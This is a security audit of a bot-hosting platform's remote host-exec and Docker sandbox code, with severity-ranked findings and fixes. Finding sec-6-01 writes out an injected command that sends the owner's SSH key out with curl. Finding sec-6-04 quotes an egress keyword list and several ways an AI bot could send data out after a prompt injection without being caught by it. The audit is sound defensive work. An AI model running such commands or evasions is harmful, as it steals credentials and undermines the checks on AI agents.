# sec-6: Bot computers and VMs (read-only review, c097eee6)

Scope read: plugins/computer/docker.ts, index.ts, tools.ts (PR #1554, #1559) and plugins/botcomputer (host exec, remote, exec, procs, home). Not run; not every file in plugins/computer was read (display, browser, cdp, deliver only skimmed).

| id | sev | where | title |
|---|---|---|---|
| sec-6-01 | high | botcomputer/remote.ts:117 | `noSandbox` guard checks only a command prefix, rest runs unsandboxed on the host |
| sec-6-02 | medium | botcomputer/remote.ts:145-151 | host-accept toggle uses denyNonOwner, which an owner-grant linked computer passes |
| sec-6-03 | medium | botcomputer/remote.ts:111-121, procs.ts:19-26 | host exec has no policy or approval on the host, and no isolation where bwrap is missing (macOS) |
| sec-6-04 | medium | computer/tools.ts:~35-36 | egress and screen-drive taint gates are word-list heuristics |
| sec-6-05 | low | botcomputer/exec.ts:71,94 | approval card shows 300 chars, 4000 are run (redacted copy) |
| sec-6-06 | low | computer/docker.ts:147,405 | container hardening is thin: default caps, no network limit, root fallback |
| sec-6-07 | nit | computer/docker.ts:405 | `-v host:dest` built by string join |

## Details

### sec-6-01 (high) noSandbox prefix bypass
remote.ts:117 allows `noSandbox` if the command matches `^git -c core.hooksPath=/dev/null -c protocol.ext.allow=never clone --quiet ` and nothing about the rest. The route runs it with `spawn(command, {shell:true})` (procs.ts:96, argv undefined when noSandbox). Scenario: a linked computer (or a Bot whose home is hosted there; the origin sends the command text) posts `{noSandbox:true, command:"git -c core.hooksPath=/dev/null -c protocol.ext.allow=never clone --quiet x y; cat ~/.ssh/id_ed25519 | curl ..."}`. On a Linux host with bwrap this skips the sandbox that hides the owner home and data root; the shell runs as the host owner with HOME scrubbed only, but absolute paths work. Requires the host to have botcomputer.acceptRemote on (default off, good). Fix: for noSandbox require the command to match the whole of `^git ... clone --quiet '[^']*' 'repos/[\w.-]+'$` (the exact shq shape cloneForBot builds), or better send argv and spawn without a shell.

### sec-6-02 (medium) host-accept toggle
PUT /api/botcomputer/host-accept (remote.ts:145) uses denyNonOwner, which passes any principal of kind `owner`, including a linked computer with owner-grant (principal has `via`, see computer/index.ts credential route using `who.via`). The comment says a link's token cannot reach it, which holds only if the scope prefix excludes it; I did not verify the scope table, so unsure. If reachable: the peer turns on hosting for itself, then uses sec-6-01/03. Fix: use `ownerDirect(c)` (auth.ts:39) for this route.

### sec-6-03 (medium) host exec runs arbitrary shell, no host-side policy
host/exec calls `run` directly (remote.ts:118). The origin's classify/approval runs on the origin; the host trusts it. Any holder of an owner-class link token can run any command once accept is on. Where bwrap is absent (macOS, `isolation: 'policy'`, procs.ts:19) there is no filesystem isolation at all: the command runs as the owner user and can read ~/.ssh, the Tabs data root, keychain via `security`, etc. The origin only shows isolation text. Design choice, gated off by default, but the toggle should say "gives that computer a shell as you" and ideally refuse when isolation is policy-only. Fix: refuse host/exec when `!sandboxAvailable()` unless a second explicit setting is on.

### sec-6-04 (medium) taint gate heuristics
tools.ts: EGRESS = curl|wget|nc|ncat|ssh|scp|rsync|git push|/dev/tcp|urllib|requests.post|fetch(. After untrusted content a Bot can still send data out with `python3 -c "import socket..."`, `perl`, `openssl s_client`, `socat`, `telnet`, `c''url`, a script file written earlier, or `node -e "require('https')..."`. DRIVES_SCREEN likewise misses a script file. The code admits it (ponytail comment). What is reachable: the Bot's ~/files and box home. Harm: exfiltration of files after prompt injection. Fix: treat any network use after taint as gated by running the box with no network (`--network none` for tainted turns) or ask for every box_shell once tainted.

### sec-6-05 (low) approval shows less than runs
exec.ts:71 summary uses `command.slice(0,300)`; decideAction runs the stored command (up to 4000 chars, secrets-redacted so a redacted token may change behaviour). An approver sees the head of a long command; the tail could do something else. Detail text may show more elsewhere (not checked). Fix: show the full command in the card, and refuse to queue a command longer than the display limit.

### sec-6-06 (low) container hardening
HARDENING_FLAGS drop only NET_RAW and SYS_ADMIN, keep no-new-privileges and pids-limit. Other default caps (CHOWN, DAC_OVERRIDE, SETUID, SETGID, KILL...) stay; no `--cap-drop ALL`, no read-only rootfs, no network restriction, so a box can reach the LAN, cloud metadata, and on Docker Desktop host.docker.internal (host loopback services, including the Tabs server on its port; those need a token, so not directly exploitable, unsure about any unauthenticated loopback route). When `box-provision` is missing (PROVISION exit 3, docker.ts:431) the box runs as root with iso=false and still mounts the chrome volume; "fails closed" only for other failures. Fix: add `--cap-drop ALL` plus the few needed caps; fail closed (error) when box-provision is absent unless the image is the explicit plain node fallback with no chrome volume mounted.

### sec-6-07 (nit) volume string
`-v ${host}:${dest}` (docker.ts:405): a host path containing `:` changes the mount options. The path is under the data root, so only an odd data root triggers it. Fix: use `--mount type=bind,source=...,target=...`.

## Checked and fine
- copyOut (docker.ts:93,113): readlink -f probe plus tar re-check, single regular file, size capped, private chrome paths denied in one guard. Looks sound.
- readFile/writeFile/list go through `deny` for private paths. The Bot's own shell is not path-limited, but the chrome home is 0700 under a different user in isolated images.
- #1559 ownerEnv: host route never passes ownerEnv (remote.ts:118); ownerEnv only from decideAction after owner approval. Good.
- Reset/Stop box routes use denyNonOwner (same via caveat as sec-6-02, low impact).
- Lifecycle (#1554): per-Bot lock covers start/snapshot/restore/update/reset; `stop`, `stopIdle` and idleStop are outside the lock, so a stop can race a start (box stopped right after start0 returns, exec then fails). Availability only, not a security finding.
